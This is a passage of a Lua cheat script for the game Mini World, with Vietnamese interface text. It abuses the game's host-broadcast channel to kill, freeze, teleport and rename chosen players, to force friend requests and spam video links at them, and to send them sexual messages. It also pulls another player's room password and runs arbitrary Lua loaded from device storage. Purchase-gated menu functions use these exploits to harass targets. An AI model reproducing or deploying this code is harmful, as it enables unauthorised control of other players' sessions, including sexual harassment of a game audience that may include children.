            if dist >= airwall_radius - 0.5 and dist <= airwall_radius + 0.5 then
                local tdata = {
                    [1] = "block",
                    [2] = "placeBlock",
                    [3] = { 1001, center_x + ix, center_y + iy, center_z + iz, 0, -1 }
                }
                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            end
        end
    end
end


ShowGameTipsWithoutFilter("#c00ff00Bắt đầu phát sét lặp quanh khu vực...")

threadpool:work(function()

    local lightning_positions = {}

    for radius_mult = 1, 3 do  
        local current_radius = airwall_radius + 3 + radius_mult * 2
        
        for angle1 = 0, 360, 30 do  
            for angle2 = -60, 60, 30 do  
                local rad1 = math.rad(angle1)
                local rad2 = math.rad(angle2)
                
                local px = center_x + current_radius * math.cos(rad1) * math.cos(rad2)
                local py = center_y + current_radius * math.sin(rad2) + 5 
                local pz = center_z + current_radius * math.sin(rad1) * math.cos(rad2)
                
                table.insert(lightning_positions, {x = px, y = py, z = pz})
            end
        end
    end

    for i = 1, 20 do
        local random_angle = math.random(0, 360)
        local random_height = math.random(-10, 20)
        local random_radius = airwall_radius + math.random(2, 8)
        
        local rad = math.rad(random_angle)
        local px = center_x + random_radius * math.cos(rad)
        local py = center_y + random_height
        local pz = center_z + random_radius * math.sin(rad)
        
        table.insert(lightning_positions, {x = px, y = py, z = pz})
    end
    
    ShowGameTipsWithoutFilter("#c00ff00Đã tạo tổng cộng " .. #lightning_positions .. " vị trí sét")
    
    local index = 1
    while true do
        for i = 1, 5 do  
            local pos_index = (index + i * 7) % #lightning_positions + 1
            local pos = lightning_positions[pos_index]

            local scale = math.random(2, 5)
            local duration = math.random(15, 25)
            
            CurWorld:playSoundAndParticleEffect(
                pos.x, pos.y, pos.z, 0, 0, 0, 0,
                pos.x, pos.y, pos.z,
                'particles/aotu_06_leishenzhichui.ent', scale, duration
            )
        end
        
        index = index + 1
        if index > #lightning_positions then
            index = 1
        end
        
        threadpool:wait(0.05)  
    end
end)
end
function cggj()
    if ClientCurGame:isInGame() then
        local tdata = {
            [1] = "player",
            [2] = "setAtt",
            [3] = { AccountManager:getUin(), 99999999, 17 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function jdfk(aa)
    if not IsInMap() or not CurMainPlayer then return end
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local new_x, new_y, new_z = x / 100, (y / 100) - 1, z / 100
    local tdata = {
        [1] = "block",
        [2] = "placeBlock",
        [3] = { 1, new_x, new_y, new_z, 0, -1 }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function jdfk_all(aa)
    ShowGameTipsWithoutFilter('#cFF7aadBật thành công')
    jdfk_all_1 = true
    threadpool:work(function()
        while true do
            if not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
                break
            end
            jdfk(aa)
            threadpool:wait(0.1)
            if not jdfk_all_1 then
                ShowGameTipsWithoutFilter("#cFF7aadTắt thành công")
                break
            end
        end
    end)
end



function wjgr()
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")

GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng theo dõi\nBên phải bật và chọn mục tiêu",
    "Chức năng theo dõi",
    nil,
    function(userData, btnType)
        if btnType == 0 then  
            _G.follow_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã tắt theo dõi")
            threadpool:work(function()
                threadpool:wait(0.5)
                if not _G.follow_enabled then
                    local num = ClientCurGame:getNumPlayerBriefInfo()
                    for i = 1, num do
                        local briefInfo = ClientCurGame:getPlayerBriefInfo(i - 1)
                        if briefInfo and briefInfo.uin and briefInfo.uin > 1000 then
                            local tdata = {}
                            tdata[1] = "player"
                            tdata[2] = "setActionAttrState"
                            tdata[3] = {briefInfo.uin, 1, true}
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                            end)
                        end
                    end
                    ShowGameTipsWithoutFilter("#c00ffffĐã khôi phục di chuyển cho toàn bộ người chơi")
                end
            end)

        elseif btnType == 1 then  
            _G.follow_enabled = true

            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.follow_enabled = false
                return
            end

            LoadHomelandLuas()
            local uin_list = GetPlayerUinList()
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Không có người chơi khác trong phòng")
                _G.follow_enabled = false
                return
            end

            local data = {
                visit = {
                    history_num = "Chọn mục tiêu theo dõi",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end

            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Chọn người chơi sẽ theo bạn")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để xác nhận theo dõi")

            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")
            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            function ctrl:EnterFriendHomeBtn_OnClick()
                GetInst("UIManager"):Close("HomeEventRecord")
                ctrl.EnterFriendHomeBtn_OnClick = originalFunc
                local targetUin = this:GetClientID()

                ShowGameTipsWithoutFilter("#c00ffffĐã chọn người chơi"..targetUin..", liên tục đi theo bản thân")

                threadpool:work(function()
                    while _G.follow_enabled do

                        local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
                        local new_x = x / 100
                        local new_y = y / 100
                        local new_z = z / 100

                        local tdata = {}
                        tdata[1] = "actor";
                        tdata[2] = "tryNavigationToPos";
                        tdata[3] = {targetUin,new_x,new_y,new_z,true,true}
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                        end)

                        threadpool:wait(0.1)
                    end
                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp theo dõi đã kết thúc")
                end)
            end
        end
    end
)
end

function qzhy()
    ShowPlayerList(function(uin)
     if whitelist[uin] then

        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "player",
            [2] = "SendFriendApply",
            [3] = { uin, AccountManager:getUin() }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Ép kết bạn")
end

function sqfw()
    if ClientCurGame:isInGame() then
        local tdata = {
            [1] = "player",
            [2] = "setCheckBoxScale",
            [3] = { AccountManager:getUin(), 1000 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function qswj()
    ShowPlayerList(function(uin)
     if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "player",
            [2] = "mountActor",
            [3] = { AccountManager:getUin(), uin, -1 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Cưỡi lên người chơi")
end


function pbsw()

local DeathFrameCtrl, DeathFrameModel, DeathFrameView = GetInst("MiniUIManager"):GetMVC("DeathFrameAutoGen")

local function BlockDeathUI()

    GetInst("MiniUIManager"):CloseUI("DeathFrameAutoGen")

    ShowGameTipsWithoutFilter("#RĐã chặn cửa sổ tử vong")
end

local Old_FGUIHandleEvent = DeathFrameCtrl.FGUIHandleEvent
function DeathFrameCtrl:FGUIHandleEvent(eventName)

    if eventName == "GE_MAINPLAYER_DIE" then

        threadpool:delay(0.00000001, function()

            for i = 1, 2 do
                local tdata = {}
                tdata[1] = "player";
                tdata[2] = "setAtt";
                tdata[3] = {AccountManager:getUin(),5201314,2}

                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            end
        end)
        
        BlockDeathUI()
        return
    end

    return Old_FGUIHandleEvent(self, eventName)
end

local Old_BeforeRefresh = DeathFrameCtrl.BeforeRefresh
function DeathFrameCtrl:BeforeRefresh()
    BlockDeathUI()
    return Old_BeforeRefresh(self)
end
end

function ggmx()
    if ClientCurGame:isInGame() then
        local tdata = {
            [1] = "actor",
            [2] = "changeCustomModel",
            [3] = { AccountManager:getUin(), "mob_3501" }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function wqfm()
    if ClientCurGame:isInGame() then
        local nameList = { 5, 6, 7, 8, 10 }
        for _, enchantId in ipairs(nameList) do
            local tdata = {
                [1] = "actor",
                [2] = "addEnchant",
                [3] = { AccountManager:getUin(), 5, enchantId, 5 }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function lua_load_OnClick()
    threadpool:work(function()
        local prefix = '/storage/emulated/0/'
        local file, err = io.open(prefix .. "amn.lua", "rb")
        
        if not file then
            ShowGameTipsWithoutFilter("Không phát hiện thấy tệp")
            return
        end
        
        local content = file:read("*a")
        file:close()
        
        local status, result = pcall(loadstring(content))
        if not status then
            ShowGameTipsWithoutFilter("Lỗi: " .. tostring(result))
        else
            result()
        end
    end)
end

function Functions(texta, gnaaa)
    local songbookv = GetInst("MiniUIManager"):GetMVC("main_songbookAutoGen")
    
    function songbookv:RefreshLeftList()
        self.view.widgets.title:setText(texta[math.random(1, #texta)])
        self.view.widgets.n7:setText("Khu chức năng")
        self.view.widgets.n11:setText("")
        self.view.widgets.n12:setVisible(false)
        self.view.widgets.n29:setVisible(false)
        self.view.widgets.randomBtn:setVisible(false)
        self.view.widgets.btn1:setTitle("Xác nhận")
        self.view.widgets.n31:setText("Ai sẽ kiên nhẫn an ủi chàng thiếu niên ngây ngô ấy")
        self.view.widgets.n10:setText("ID vật phẩm đang cầm:" .. CurMainPlayer:getCurToolID())
        
local strs = {}
for i = 1, #gnaaa do
    if i == 4 then
        table.insert(strs, "Phát nhạc")   
    else
        table.insert(strs, "Chức năng" .. i .. "Khu")
    end
end
self.view.widgets.leftListView:setNumItems(#strs)

for i = 1, #strs do
    local itemObj = self.view.widgets.leftListView:getChildAt(i - 1)
    itemObj:getChild("title"):setText(strs[i])
    itemObj:setName(i)
end
end

    function songbookv:RenderListItem2(scoreDef, itemObj, i)
        itemObj:getController("推荐乐器"):setSelectedIndex(7)
        itemObj:getChild("n16"):setText(scoreDef[1])
        itemObj:getChild("n18"):setText(scoreDef[4] or ("Số thứ tự" .. i))
        itemObj:getChild("n19"):setText("")
        itemObj.path = scoreDef[3] or scoreDef[1]
        itemObj.audioname = scoreDef[2]
    end
    
    function songbookv:RefreshList()
        self.view.widgets.n9:setText("Số chức năng:" .. #gnaaa[self.selectLeftIndex])
        self.view.widgets.listView:setNumItems(#gnaaa[self.selectLeftIndex])
        for i = 1, #gnaaa[self.selectLeftIndex] do
            local itemObj = self.view.widgets.listView:getChildAt(i - 1)
            self:RenderListItem2(gnaaa[self.selectLeftIndex][i], itemObj, i)
            itemObj:setName(i)
        end
    end
    
    function songbookv:okBtnClick(obj, context)
        local itemObj = self.view.widgets.listView:getChildAt(self.selectIndex - 1)
        if itemObj.audioname then
            threadpool:work(function() itemObj.audioname(itemObj.path) end)
            ShowGameTipsWithoutFilter("#cFF7aad" .. gnaaa[self.selectLeftIndex][self.selectIndex][1] .. "Đã bật")
        else
            ShowGameTipsWithoutFilter("#cff0000Chức năng chưa được cấp quyền hoặc không tồn tại")
        end
    end
    
    function songbookv:ResourceCenterClick(obj, context)
        threadpool:work(function()
            if not ResourceCenterMidiEntryIsOpen() then
                ShowGameTipsWithoutFilter(GetS(120101))
                return
            end
            GetInst("UIManager"):Open("ResourceCenter", { lockMidi = true })
        end)
    end
    
    GetInst("MiniUIManager"):OpenUI("main_songbook", "miniui/miniworld/music_roleplay", "main_songbookAutoGen")
end

    function SetMenuFrameFAQBtn()
    getglobal("SetMenuFrame"):Hide();

    local currentDeviceID = ClientMgr:getDeviceID()

    if not author[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho tác giả", 3)
        return
    end
ShowTextInputSafe(function(text)
        local raw_Uin = text
        local roomID = ""
        local hostPassword = ""
        local num_Uin = tonumber(raw_Uin)
        local query_Uin
        
        if num_Uin then
            query_Uin = num_Uin < 1000000000 and (num_Uin + 1000000000) or num_Uin
        else
            query_Uin = raw_Uin
        end
        
        local ret, data = BuddyManager:query_friend_info(query_Uin, true)
        
        if ret == 0 and type(data) == "table" then
            local statusinfo = data.statusinfo or {}
            roomID = tostring(statusinfo[2] or "")
            local roominfo_str = statusinfo[3]
            
            if type(roominfo_str) == "string" and roominfo_str ~= "" then
                local f, err = loadstring("return " .. roominfo_str)
                if f then
                    local ok, roominfo = pcall(f)
                    if ok and type(roominfo) == "table" then
                        local pwd = roominfo.hostPassword or ""
                        if type(pwd) == "string" and pwd ~= "" then
                            hostPassword = pwd
                        end
                    end
                end
            end
        end
        
        if roomID == "" then
            ShowGameTipsWithoutFilter("#cFFAAFFThông #cFFBBEEbáo #cFFCCDDnhắc #cFFDDCCnhở#cFFEEBB: #RNgười chơi này chưa vào phòng"..hostPassword)
        elseif string.find(roomID, "-", 1, true) ~= nil then
            ShowGameTipsWithoutFilter("#cFFAAFFThông #cFFBBEEbáo #cFFCCDDnhắc #cFFDDCCnhở#cFFEEBB: #RKhông hỗ trợ theo dõi máy chủ đám mây")
        else
            FriendChat_ReqFriendRoomByUin(raw_Uin, nil, true, true)
            ShowGameTipsWithoutFilter("#cFFAAFFThông #cFFBBEEbáo #cFFCCDDnhắc #cFFDDCCnhở#cFFEEBB: #YGiải mã mật khẩu thành công"..hostPassword)
        end
        
        local roomDesc = GetInst("RoomService"):ReqQuickUpPlayerRoomInfo(raw_Uin)
        if roomDesc then
            roomDesc.lcl_outTime = os.time() + 1
            GetInst("RoomService"):EnterRoomByDesc(0, false, roomDesc)
        end
    end)
end
local rctrlLastState = false
function bfsp()
local currentDeviceID = ClientMgr:getDeviceID()
    if not author8[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho người mua", 3)
        return
    end
    GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
_G.video_broadcast_loop = false
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái tắt\nBên phải bật",
    "Phát quảng bá video",
    nil,
    function(userData, btnType)
        if btnType == 0 then
            _G.video_broadcast_loop = false
            ShowGameTipsWithoutFilter("#cFF0000Vòng lặp quảng bá video đã tắt, dừng gửi gói")
        elseif btnType == 1 then
            ShowGameTipsWithoutFilter("#c00ffffBắt đầu lặp gửi toàn bộ liên kết video trong danh sách trắng")
            local imgIdList = {
                "fe-test.mini1.cn/jsbridge/test.html?source=https://mnweb.mini1.cn/game/other/videos/HWah1bFHCK.mp4",
                "https://fe-test.mini1.cn/jsbridge/test.html",
                "source=https://mnweb.mini1.cn/game/other/videos/HWah1bFHCK.mp4&openBrowser=3&portrait=2",
                "https://activity.mini1.cn/game/videoplay.html?source=https://mnweb.mini1.cn/game/other/videos/HWah1bFHCK.mp4&openBrowser=3&portrait=2",
                "http://ws-mdownload.mini1.cn/party/20221010110704.mp4",
                "https://mdownload.miniworldgame.com/party/20230317112429.mp4",
                "http://mdownload.miniworldgame.com/party/20230317105638.mp4",
                "https://mdownload.miniworldgame.com/party/20230317160258.mp4",
                "https://www.youtube.com/watchv=otK1gH_0mtA&t=12s",
                "https://mdownload.miniworldgame.com/party/20230320125716.mp4",
                "https://mdownload.miniworldgame.com/party/20230320130658.mp4",
                "https://mdownload.miniworldgame.com/party/20230619110237.mp4",
                "https://mdownload.miniworldgame.com/party/20240124143704.mp4",
                "https://www.bilibili.com/video/BV1pL411v7Aw?t=35.0",
                "https://youtu.be/TnvKu0I84tI"
            }
            _G.video_broadcast_loop = true
            local targetUinList = {}
            ShowPlayerList(function(uin)
                table.insert(targetUinList, uin)
            end, "Đỉnh")
            threadpool:work(function()
                while _G.video_broadcast_loop do
                    threadpool:wait(0.1)
                    for _, imgid in ipairs(imgIdList) do
                        if not _G.video_broadcast_loop then
                            break
                        end
                        for _, uin in ipairs(targetUinList) do
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, {"player", "openVideoUrl",{uin,imgid}})
                        end
                    end
                end
                ShowGameTipsWithoutFilter("#cFF0000Vòng lặp gửi video đã hoàn tất hoặc bị dừng thủ công")
            end)
        end
    end
)
end
function cjms()
local currentDeviceID = ClientMgr:getDeviceID()
    if not author7[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho người mua", 3)
        return
    end
    GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng hạ gục tức thì\nBên phải bật và chọn mục tiêu",  
    "Đóng",  
    nil, 
    function(userData, btnType)
        if btnType == 0 then 
            _G.cjms_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng hạ gục tức thì")
        elseif btnType == 1 then 
            _G.cjms_enabled = true
            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.cjms_enabled = false
                return
            end
            LoadHomelandLuas()
            local uin_list = GetPlayerUinList()
            
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                _G.cjms_enabled = false
                return
            end
            local data = {
                visit = {
                    history_num = "Chọn mục tiêu hạ gục tức thì",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end
            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần hạ gục tức thì")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để bắt đầu hạ gục tức thì")

            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")

            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            
            function ctrl:EnterFriendHomeBtn_OnClick()

                GetInst("UIManager"):Close("HomeEventRecord")

                ctrl.EnterFriendHomeBtn_OnClick = originalFunc

                local targetUin = this:GetClientID()
                
                ShowGameTipsWithoutFilter("#c00ffffĐã chọn người chơi:" .. targetUin .. ", bắt đầu vòng lặp hạ gục tức thì 1000 lần không nghỉ")

                threadpool:work(function()
                    local myUin = AccountManager:getUin()
                    
                    while _G.cjms_enabled do
                        threadpool:wait(0.05)
                        for loopCount = 1, 10 do
                            if not _G.cjms_enabled then
                                break
                            end
                            local dAttack = {
                                [1] = "gamerule",
                                [2] = "setKillNotify",
                                [3] = {true}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, dAttack)
                            end)
                            
                            
                            local diAttack = {
                                [1] = "gamerule",
                                [2] = "setScoreKillPlayer",
                                [3] = {100}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, diAttack)
                            end)
                            if loopCount % 10 == 1 then
                                local keepDisable = {
                                    [1] = "player",
                                    [2] = "setActionAttrState",
                                    [3] = {targetUin, 32, false}
                                }
                                pcall(function()
                                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, keepDisable)
                                end)
                            end
                            
                            local disableAttack = {
                                [1] = "player",
                                [2] = "forceOpenBoxUI",
                                [3] = {targetUin,797}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, disableAttack)
                            end)
                            local setNick = {
                                [1] = "actor",
                                [2] = "setnickname",
                                [3] = {targetUin,'#RChó'}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, setNick)
                            end)
                            
                            local changeModel = {
                                [1] = "actor",
                                [2] = "changeCustomModel",
                                [3] = {targetUin,[=[mob_3407]=]}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, changeModel)
                            end)
                            
                            local lockAttack = {
                                [1] = "player",
                                [2] = "setActionAttrState",
                                [3] = {targetUin,32,false}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, lockAttack)
                            end)
                            local setAttackable = {
                                [1] = "player",
                                [2] = "setActionAttrState",
                                [3] = {targetUin, 64, true}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, setAttackable)
                            end)
                            local clearBuff = {
                                [1] = "buff",
                                [2] = "clearAllBuff",
                                [3] = {targetUin}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, clearBuff)
                            end)
                            local t1 = {
                                [1] = "actor",
                                [2] = "playBodyEffectByFile",
                                [3] = {targetUin, "jiguang01", true}
                            }
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t1) 
                            end)
                            
                            local t10 = {
                                [1] = "actor",
                                [2] = "playBodyEffectByFile",
                                [3] = {targetUin, "aotu_06_leishenzhichui", true}
                            }
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t10) 
                            end)
                            local t2 = {
                                [1] = "player",
                                [2] = "setAtt",
                                [3] = {targetUin, 1, 1}
                            }
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t2) 
                            end)
                            local t3 = {
                                [1] = "player",
                                [2] = "setAtt",
                                [3] = {targetUin, 1, 2}
                            }
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t3) 
                            end)
                            local t4 = {
                                [1] = "actor",
                                [2] = "playerHurt",
                                [3] = {myUin, targetUin, 1.8e+308, 0}
                            }
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t4) 
                            end)
                            if loopCount % 10 == 0 then
                                ShowGameTipsWithoutFilter("#c00ffffTiến độ vòng này " .. loopCount .. "/10")
                            end
                        end
                        if not _G.cjms_enabled then
                            break
                        end
                        ShowGameTipsWithoutFilter("#c00ffffĐã hoàn thành 10 lần hạ gục tức thì, tạm dừng 1 giây để tránh treo")
                        threadpool:wait(1)
                    end
                    local enableAttack = {
                        [1] = "player",
                        [2] = "setActionAttrState",
                        [3] = {targetUin, 32, true}
                    }
                    pcall(function()
                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, enableAttack)
                        ShowGameTipsWithoutFilter("#c00ff00Đã khôi phục khả năng tấn công của mục tiêu")
                    end)
                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp hạ gục tức thì đã chấm dứt")
                end)
            end
        end
    end
)
end
function zdcr()
local currentDeviceID = ClientMgr:getDeviceID()
    if not author6[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho người mua", 3)
        return
    end
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng\nBên phải bật và chọn mục tiêu",
    "Đóng",
    nil,
    function(userData, btnType)
        if btnType == 0 then
            _G.cr_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng")
            threadpool:work(function()
                threadpool:wait(0.5)
                if not _G.cr_enabled then
                    local num = ClientCurGame:getNumPlayerBriefInfo()
                    for i = 1, num do
                        local briefInfo = ClientCurGame:getPlayerBriefInfo(i - 1)
                        if briefInfo and briefInfo.uin and briefInfo.uin > 1000 then
                            local tdata = {}
                            tdata[1] = "player"
                            tdata[2] = "setActionAttrState"
                            tdata[3] = {briefInfo.uin, 1, true}
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                            end)
                        end
                    end
                    ShowGameTipsWithoutFilter("#c00ffffĐã khôi phục di chuyển cho tất cả người chơi")
                end
            end)
        elseif btnType == 1 then
            _G.cr_enabled = true
            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.cr_enabled = false
                return
            end
            LoadHomelandLuas()
            local uin_list = GetPlayerUinList()
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                _G.cr_enabled = false
                return
            end
            local data = {
                visit = {
                    history_num = "Chọn mục tiêu",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end
            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần thao tác")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để bắt đầu")
            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")
            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            function ctrl:EnterFriendHomeBtn_OnClick()
                GetInst("UIManager"):Close("HomeEventRecord")
                ctrl.EnterFriendHomeBtn_OnClick = originalFunc
                local targetUin = this:GetClientID()
                ShowGameTipsWithoutFilter("#c00ffffĐã chọn người chơi:" .. targetUin .. ", bắt đầu vòng lặp đưa lên đầu mình")
                threadpool:work(function()
                    local loopCount = 0
                    while _G.cr_enabled do
                        loopCount = loopCount + 1
                        local myX, myY, myZ = CurMainPlayer:getPosition(0, 0, 0)
                        local target_x, target_y, target_z = myX / 100, myY / 100 -0.1, myZ / 100+1
                        local tdata1 = {
                            [1] = "player",
                            [2] = "setPosition",
                            [3] = { targetUin, target_x, target_y, target_z }
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata1) 
                        end)
                        local tdata2 = {}
                        tdata2[1] = "player"
                        tdata2[2] = "setActionAttrState"
                        tdata2[3] = {targetUin, 1, false}
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata2) 
                        end)
 local tdata3 = {
                            [1] = "player",
                            [2] = "playAct",
                            [3] = {targetUin, 15}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata3) 
                        end)
                        local tdata4 = {
                            [1] = "player",
                            [2] = "notifyGameInfo2Self",
                            [3] = {targetUin, "A~~ cái 78 của bố to quá, con thích lắm, mạnh lên~ a~ mạnh lên"}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata4) 
                        end)
                        local tdata5 = {
                            [1] = "player",
                            [2] = "notifyGameInfo2Self",
                            [3] = {AccountManager:getUin(), "A~~ cái 78 của bố to quá, con thích lắm, mạnh lên~ a~ mạnh lên"}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata5) 
                        end)
                        MusicClubSyncIns:sysncEquipWeapon(AccountManager:getUin(), 12285)
CurMainPlayer:playAct(600113)
                        local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
local new_x = x / 100
local new_y = y / 100
local new_z = z / 100
threadpool:wait(0.1) 
CurWorld:playSoundAndParticleEffect(new_x, new_y, new_z, 'buff.buff_balala_xiaolan', 70, 50, 0, new_x, new_y, new_z, 0, 1, 100)
                        threadpool:wait(0.1)
                    end
                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp kết thúc")
                end)
            end
        end
    end
)
end
function zdtzw()
local currentDeviceID = ClientMgr:getDeviceID()
    if not author5[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho người mua", 3)
        return
    end
    GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
local defaultItemId = 15509
ShowTextInputSafe(function(text)
    local itemId = tonumber(text)
    if not itemId or itemId <= 0 then
        ShowGameTipsWithoutFilter("#cFF0000Hãy nhập ID vật phẩm hợp lệ!")
        return
    end
    GetInst("MessageBoxInterface"):dualBtnBox(
        "Bên trái dừng\nBên phải bật\n#c00ffffID vật phẩm hiện tại:" .. itemId,
        "Điều khiển",
        nil,
        function(userData, btnType)
            if btnType == 0 then
